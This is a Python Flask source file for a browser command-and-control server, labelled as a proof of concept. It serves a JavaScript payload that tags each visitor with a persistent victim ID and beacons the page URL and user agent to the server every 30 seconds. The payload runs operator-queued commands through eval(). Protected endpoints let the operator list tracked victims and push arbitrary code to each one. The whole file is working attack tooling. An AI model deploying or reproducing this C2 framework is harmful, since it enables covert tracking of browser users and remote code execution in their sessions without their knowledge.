from flask import Flask, request, jsonify
from flask_cors import CORS
from collections import defaultdict
import datetime
import secrets
import hashlib

app = Flask(__name__)
CORS(app)

victims = defaultdict(dict)
commands = {}

PORT = 8000

SERVER_TOKEN = secrets.token_urlsafe(20)

def verify_token(token):
    return secrets.compare_digest(token or "", SERVER_TOKEN)

@app.route('/payload.js')
def payload():
    return f"""
(function() {{
    const C2_SERVER = 'http://localhost:{PORT}';
    const TOKEN = '{SERVER_TOKEN}';
    
    let victimId = localStorage.getItem('victim_id');
    if (!victimId) {{
        victimId = Math.random().toString(36).substring(2) + Date.now().toString(36);
        localStorage.setItem('victim_id', victimId);
    }}
    
    function beacon() {{
        fetch(C2_SERVER + '/beacon', {{
            method: 'POST',
            headers: {{'Content-Type': 'application/json'}},
            body: JSON.stringify({{
                victim_id: victimId,
                url: window.location.href,
                userAgent: navigator.userAgent,
                timestamp: new Date().toISOString(),
                token: TOKEN
            }})
        }})
        .then(r => r.json())
        .then(data => {{
            if (data.commands && data.commands.length > 0) {{
                data.commands.forEach(cmd => {{
                    try {{
                        eval(cmd);
                    }} catch(e) {{
                        console.error('Command execution failed:', e);
                    }}
                }});
            }}
        }})
        .catch(e => console.error('Beacon failed:', e));
    }}
    beacon();
    setInterval(beacon, 30000);
}})();
    """, 200, {'Content-Type': 'application/javascript'}

@app.route('/beacon', methods=['POST'])
def beacon():
    data = request.get_json()
    
    if not data:
        return jsonify({"error": "Bad Request"}), 400
    
    victim_id = data.get('victim_id')
    
    if not victim_id:
        return jsonify({"error": "Invalid data"}), 400
    
    # Track or update victim
    if victim_id in victims:
        victims[victim_id]['visit_count'] += 1
        victims[victim_id]['last_seen'] = datetime.datetime.now().isoformat()
        print(f"🔄 Returning victim: {victim_id[:8]}... (Visit #{victims[victim_id]['visit_count']})")
    else:
        victims[victim_id] = {
            'first_seen': datetime.datetime.now().isoformat(),
            'last_seen': datetime.datetime.now().isoformat(),
            'visit_count': 1,
            'user_agent': data.get('userAgent', 'Unknown'),
            'url': data.get('url', 'Unknown')
        }
        print(f"✅ New victim: {victim_id[:8]}...")
    
    # Return any pending commands
    victim_commands = commands.get(victim_id, [])
    commands[victim_id] = []  # Clear after sending
    
    return jsonify({
        "status": "ok",
        "victim_id": victim_id,
        "commands": victim_commands
    })

@app.route('/victims')
def list_victims():
    """List all tracked victims"""
    token = request.args.get('token')
    
    if not verify_token(token):
        return jsonify({"error": "Unauthorized"}), 401
    
    return jsonify({
        "total_unique_victims": len(victims),
        "victims": dict(victims)
    })

@app.route('/command', methods=['POST'])
def send_command():
    """Queue a command for a specific victim"""
    token = request.args.get('token')
    
    if not verify_token(token):
        return jsonify({"error": "Unauthorized"}), 401
    
    data = request.get_json()
    victim_id = data.get('victim_id')
    command = data.get('command')
    
    if not victim_id or not command:
        return jsonify({"error": "Missing victim_id or command"}), 400
    
    if victim_id not in commands:
        commands[victim_id] = []
    
    commands[victim_id].append(command)
    print(f"📤 Command queued for {victim_id[:8]}...")
    
    return jsonify({"status": "ok", "queued": True})

@app.route('/health')
def health():
    """Public health check (no token required)"""
    return jsonify({"status": "ok", "t": datetime.datetime.now().isoformat()})

if __name__ == '__main__':
    print(f"""
╔══════════════════════════════════════════════════════════════╗
║           BLOCKCHAIN C2 SERVER - PoC                         ║
╠══════════════════════════════════════════════════════════════╣
║ Server running on: http://localhost:{PORT}                     ║
║ Token: {SERVER_TOKEN}                           ║
║                                                              ║
║ Protected Endpoints:                                         ║
║   • /victims       - List tracked victims                    ║
║   • /command       - Send commands to victims                ║
║                                                              ║
║ Public Endpoints:                                            ║
║   • /payload.js    - Agent payload                           ║
║   • /beacon        - Beacon update                           ║
║   • /health        - Server status                           ║
╚══════════════════════════════════════════════════════════════╝
    """)
    app.run(host='0.0.0.0', port=PORT, debug=True)
